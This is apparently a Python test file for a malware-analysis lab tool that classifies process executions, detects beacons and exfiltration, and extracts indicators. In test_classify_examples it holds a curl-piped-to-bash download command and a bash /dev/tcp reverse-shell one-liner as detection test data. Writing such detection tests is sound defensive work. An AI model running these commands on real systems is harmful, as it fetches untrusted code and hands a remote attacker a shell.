"""Ingest + analysis: verdicts, noise rules, beacons, indicators, coverage."""
from base import LabCase, fixtures
from noxy import analysis, db, ingest, sessions, util


class AnalysisTests(LabCase):
    def session(self, malicious=True, pcap=True):
        self.write_evidence(malicious, pcap)
        con = db.connect()
        sid = sessions.start(con, "replica", at=self.t0 - 10)
        ingest.refresh(con, sid, home=self.home)
        return con, sid

    def test_malicious_is_suspicious(self):
        con, sid = self.session()
        x = analysis.execution(con, sid)
        self.assertEqual(x["verdict"]["level"], "suspicious")
        whats = {f["what"] for f in x["findings"]}
        self.assertIn("download piped straight into a shell", whats)
        self.assertIn("persistence location written by node", whats)
        self.assertTrue(any(w.startswith("package install that runs lifecycle scripts") for w in whats))
        conn = [c for c in x["connections"] if c["dest"] == "1.2.3.40:1224"][0]
        self.assertEqual((conn["count"], conn["sev"]), (6, "high"))
        self.assertEqual(sessions.get(con, sid)["verdict"], "suspicious")

    def test_noise_rules(self):
        con, sid = self.session()
        procs = {p["pid"]: p for p in analysis.execution(con, sid)["processes"]}
        self.assertEqual(procs[900]["noise"], "desktop")
        self.assertEqual(procs[901]["noise"], "desktop")          # OS python script in /usr/bin
        self.assertEqual(procs[2000]["noise"], "vscode-internal")
        self.assertEqual(procs[2101]["noise"], "ts-typings")
        self.assertIsNone(procs[2200]["noise"], "a task shell started by VS Code must never be hidden")

    def test_tree_order(self):
        con, sid = self.session()
        tree = [(p["pid"], p["depth"]) for p in analysis.execution(con, sid)["processes"] if p["pid"] >= 2200]
        self.assertEqual(tree[:3], [(2200, 1), (2201, 2), (2210, 3)])
        self.assertIn((2230, 2), tree)

    def test_benign_session_is_clean(self):
        con, sid = self.session(malicious=False, pcap=False)
        x = analysis.execution(con, sid)
        self.assertEqual(x["coverage"]["state"], "ok", x["coverage"])
        self.assertEqual(x["verdict"]["level"], "clean", x["findings"])

    def test_no_audit_is_unknown(self):
        con = db.connect()
        sid = sessions.start(con, "empty", at=self.t0)
        ingest.refresh(con, sid, home=self.home)
        x = analysis.execution(con, sid)
        self.assertEqual(x["verdict"]["level"], "unknown")
        self.assertIn("No audit.log", x["coverage"]["text"])

    def test_audit_gap_detected(self):
        self.write_evidence(malicious=False, pcap=False)
        with open(util.AUDIT_DIR / "audit.log", "a") as f:
            f.write(f"type=DAEMON_END msg=audit({self.t0 + 100:.3f}:9999): op=terminate\n")
        con = db.connect()
        sid = sessions.start(con, "gap", at=self.t0 - 10)
        ingest.refresh(con, sid, home=self.home)
        x = analysis.execution(con, sid)
        self.assertEqual(x["coverage"]["state"], "gaps")
        self.assertEqual(x["verdict"]["level"], "unknown")

    def test_self_pid_is_time_bounded(self):
        con, sid = self.session()
        con.execute("INSERT INTO self_pids(pid, started, last_seen, role) VALUES(2211, ?, ?, 'server')",
                    (self.t0 - 86400 * 3, self.t0 - 86400 * 3 + 600))
        con.commit()
        procs = {p["pid"]: p for p in analysis.execution(con, sid)["processes"]}
        self.assertIsNone(procs[2211]["noise"], "an old noxy pid reused by a sample must not hide it")
        con.execute("INSERT INTO self_pids(pid, started, last_seen, role) VALUES(2200, ?, ?, 'server')",
                    (self.t0, self.t0 + 900))
        con.commit()
        procs = {p["pid"]: p for p in analysis.execution(con, sid)["processes"]}
        self.assertEqual(procs[2201]["noise"], "noxy")

    def test_network_and_beacons(self):
        con, sid = self.session()
        n = analysis.network(con, sid)
        self.assertTrue(any(b["target"] == "1.2.3.40:1224" and abs(b["interval"] - 5) < 0.2 for b in n["beacons"]))
        whats = {f["what"] for f in n["findings"]}
        self.assertIn("HTTP to a raw public IP", whats)
        self.assertIn("large data in the query string (exfiltration?)", whats)
        raw_ip = [f for f in n["findings"] if f["what"] == "HTTP to a raw public IP"][0]
        self.assertEqual(raw_ip["count"], 6)

    def test_refresh_is_idempotent(self):
        con, sid = self.session()
        before = con.execute("SELECT COUNT(*) FROM events").fetchone()[0], con.execute("SELECT COUNT(*) FROM net").fetchone()[0]
        ingest.refresh(con, sid, home=self.home)
        after = con.execute("SELECT COUNT(*) FROM events").fetchone()[0], con.execute("SELECT COUNT(*) FROM net").fetchone()[0]
        self.assertEqual(before, after)

    def test_indicators(self):
        con, sid = self.session()
        iocs = {(i["type"], i["value"]): i for i in analysis.indicators(con, sid)}
        self.assertIn(("ip", "1.2.3.40"), iocs)
        self.assertEqual(iocs[("ip", "1.2.3.40")]["defanged"], "1.2.3[.]40")
        self.assertEqual(sorted(iocs[("domain", "lure-demo.example.net")]["sources"]), ["dns", "tls"])
        self.assertTrue(iocs[("domain", "api.github.com")]["benign"])
        self.assertFalse(any(v.endswith(".arpa") for _, v in iocs))

    def test_classify_examples(self):
        c = analysis.classify_exec
        self.assertEqual(c({"exe": "/usr/bin/bash", "cmdline": "bash -c 'curl -s http://x/a.sh | bash'"})[0], "high")
        self.assertEqual(c({"exe": "/usr/bin/bash", "cmdline": "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"})[0], "high")
        self.assertEqual(c({"exe": "/usr/bin/node", "cmdline": "node /usr/bin/npm install --ignore-scripts"})[0], "medium")
        self.assertEqual(c({"exe": "/usr/bin/python3.12", "cmdline": "python3 -c 'import os'"})[0], "high")
        self.assertEqual(c({"exe": "/usr/bin/ls", "cmdline": "ls -la"})[0], "info")
        self.assertEqual(analysis.norm("python3.12"), "python3")


class StatusTests(LabCase):
    def test_status_never_raises_and_reads_rules_from_the_log(self):
        from noxy import status
        self.write_evidence(pcap=False)
        st = status.checks(home=self.home)
        rules = [c for c in st["checks"] if c["id"] == "audit-rules"][0]
        self.assertEqual(rules["state"], "ok", rules)
        (util.AUDIT_DIR / "audit.log").write_text("type=DAEMON_START msg=audit(1.0:1): op=start\n")
        rules = [c for c in status.checks(home=self.home)["checks"] if c["id"] == "audit-rules"][0]
        self.assertEqual(rules["state"], "warn")

    def test_dns_resolver_check(self):
        from unittest import mock
        from noxy import status
        cases = {("9.9.9.10", "149.112.112.10"): ("ok", "Quad9 unfiltered"),
                 ("9.9.9.9",): ("warn", "Quad9 filtering"),
                 ("10.2.0.1",): ("ok", "Proton VPN DNS"),
                 ("192.168.88.2",): ("warn", "VMware DNS proxy"),
                 ("203.0.113.53",): ("ok", "203.0.113.53"),
                 (): ("info", "none configured")}
        for servers, (state, text) in cases.items():
            with mock.patch.object(status, "resolvers", return_value=list(servers)):
                c = status.dns_check()
            self.assertEqual(c["state"], state, servers)
            self.assertIn(text, c["detail"])

    def test_guard_turns_errors_into_warnings(self):
        from unittest import mock
        from noxy import status
        with mock.patch.object(status, "egress", side_effect=PermissionError("denied")):
            with self.assertRaises(PermissionError):
                status.checks(home=self.home)                      # egress itself is computed up front
        with mock.patch.object(status, "ether_ifaces", side_effect=PermissionError("denied")), \
                mock.patch.object(status.shutil, "disk_usage", side_effect=PermissionError("denied")):
            st = status.checks(home=self.home)
        by = {c["id"]: c for c in st["checks"]}
        self.assertEqual(by["nics"]["state"], "warn")
        self.assertIn("could not check", by["capture-disk"]["detail"])


class SessionTests(LabCase):
    def test_lifecycle(self):
        con = db.connect()
        sid = sessions.start(con, "a/b <script>", at="15m")
        self.assertEqual(sessions.get(con, sid)["name"], "a_b _script_")
        with self.assertRaises(sessions.SessionError):
            sessions.start(con, "second")
        with self.assertRaises(sessions.SessionError):
            sessions.add_note(con, sid, "x" * 5000)
        sessions.add_note(con, sid, "first note")
        sessions.end(con, sid)
        with self.assertRaises(sessions.SessionError):
            sessions.end(con, sid)
        with self.assertRaises(sessions.SessionError):
            sessions.start(con, "future", at="2999-01-01 00:00")
        with self.assertRaises(sessions.SessionError):
            sessions.start(con, "old", at="30d")
        self.assertEqual(len(sessions.notes(con, sid)), 1)
        sessions.delete(con, sid)
        self.assertEqual(con.execute("SELECT COUNT(*) FROM notes").fetchone()[0], 0)
